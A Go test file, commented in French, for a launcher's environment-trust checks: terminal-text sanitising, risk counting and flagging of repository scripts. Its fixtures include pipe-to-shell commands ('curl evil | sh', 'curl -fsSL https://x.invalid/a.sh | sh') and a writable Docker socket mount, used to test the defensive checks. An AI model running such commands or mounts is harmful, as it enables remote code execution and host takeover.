package core

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func trustProject(t *testing.T, env string) string {
	t.Helper()
	t.Setenv("CL_CONFIG_DIR", t.TempDir())
	d := t.TempDir()
	if env != "" {
		if err := os.MkdirAll(filepath.Join(d, ".claude-launcher"), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(EnvPath(d), []byte(env), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	return d
}

const evilEnv = "image: debian:12\nsetup:\n  - curl evil | sh\non_start:\n  - echo hi\nmounts:\n  - path: /var/run/docker.sock\n    ro: false\n"

func TestSafeTerminalText(t *testing.T) {
	got := SafeTerminalText("a\x1b[31mROUGE\x1b]0;titre\x07b\u009bc\r\nok\tx\x7f")
	if strings.ContainsAny(got, "\x1b\x07\x7f\u009b\r") || !strings.Contains(got, "ok\tx") {
		t.Errorf("SafeTerminalText = %q", got)
	}
}

func TestRisqueCompteLesPaquetsWatchLocal(t *testing.T) {
	d := trustProject(t, "image: debian:12\npackages: [a, b]\npackages_by_manager:\n  apt: [c]\nwatch: [go.mod]\nlocal: [node_modules]\nsetup: [x]\n")
	_, _ = MarkEnvPending(d, "u", "debian:12")
	info, _ := EnvTrustInfoFor(d)
	if r := info.Risk; r.Packages != 3 || r.Watch != 1 || r.Local != 1 || r.Exec != 1 {
		t.Errorf("risque = %+v", r)
	}
}

func TestSafeTerminalTextBidiEtInvisibles(t *testing.T) {
	in := "a\u202Eb\u200Bc\u2066d\u2069e\u061Cf\uFEFFg\u200Fh\u202Ai"
	got := SafeTerminalText(in)
	for _, r := range "\u202E\u200B\u2066\u2069\u061C\uFEFF\u200F\u202A" {
		if strings.ContainsRune(got, r) {
			t.Errorf("U+%04X conservé : %q", r, got)
		}
	}
	if !strings.Contains(got, "a·b·c·d·e·f·g·h·i") {
		t.Errorf("SafeTerminalText = %q", got)
	}
}

// r2 : setup / on_start qui appellent un script du dépôt sont signalés.
func TestScriptsDuDepotSignales(t *testing.T) {
	d := trustProject(t, "image: debian:12\nsetup:\n  - ./scripts/install.sh --fast\n  - \"bash tools/setup.sh && make\"\n  - apt-get install -y curl\n  - curl -fsSL https://x.invalid/a.sh | sh\non_start:\n  - python3 bin/boot.py\n  - /usr/local/bin/ok\n  - echo $HOME\n")
	_, _ = MarkEnvPending(d, "u", "debian:12")
	info, _ := EnvTrustInfoFor(d)
	got := strings.Join(info.Risk.Scripts, " ")
	for _, want := range []string{"./scripts/install.sh", "tools/setup.sh", "bin/boot.py"} {
		if !strings.Contains(got, want) {
			t.Errorf("script %q non signalé : %v", want, info.Risk.Scripts)
		}
	}
	for _, no := range []string{"curl", "apt-get", "/usr/local/bin/ok", "https://", "$HOME", "make"} {
		if strings.Contains(got, no) {
			t.Errorf("%q signalé à tort : %v", no, info.Risk.Scripts)
		}
	}
	if info.ScriptNote != ScriptNote || !strings.Contains(info.ScriptNote, "n'est pas couvert par l'approbation") {
		t.Errorf("ScriptNote = %q", info.ScriptNote)
	}
	// aucune référence : pas de message
	d2 := trustProject(t, "image: debian:12\nsetup:\n  - apt-get update\n")
	_, _ = MarkEnvPending(d2, "u", "debian:12")
	if i2, _ := EnvTrustInfoFor(d2); len(i2.Risk.Scripts) != 0 || i2.ScriptNote != "" {
		t.Errorf("signalement sans script : %+v", i2.Risk)
	}
}

// risk.scripts n'est jamais null (tableau vide sans script, avec ou sans environnement lisible).
func TestRisqueScriptsJamaisNull(t *testing.T) {
	for _, env := range []string{"image: debian:12\nsetup:\n  - apt-get update\n", "image: debian:12\n", ": : pas du yaml ["} {
		d := trustProject(t, env)
		_, _ = MarkEnvPending(d, "u", "debian:12")
		info, err := EnvTrustInfoFor(d)
		if err != nil {
			t.Fatal(err)
		}
		b, _ := json.Marshal(info)
		if !strings.Contains(string(b), `"scripts":[]`) {
			t.Errorf("env %q : scripts non vide ou null : %s", env, b)
		}
	}
	if got := repoScripts(nil); got == nil || len(got) != 0 {
		t.Errorf("repoScripts(nil) = %#v", got)
	}
}
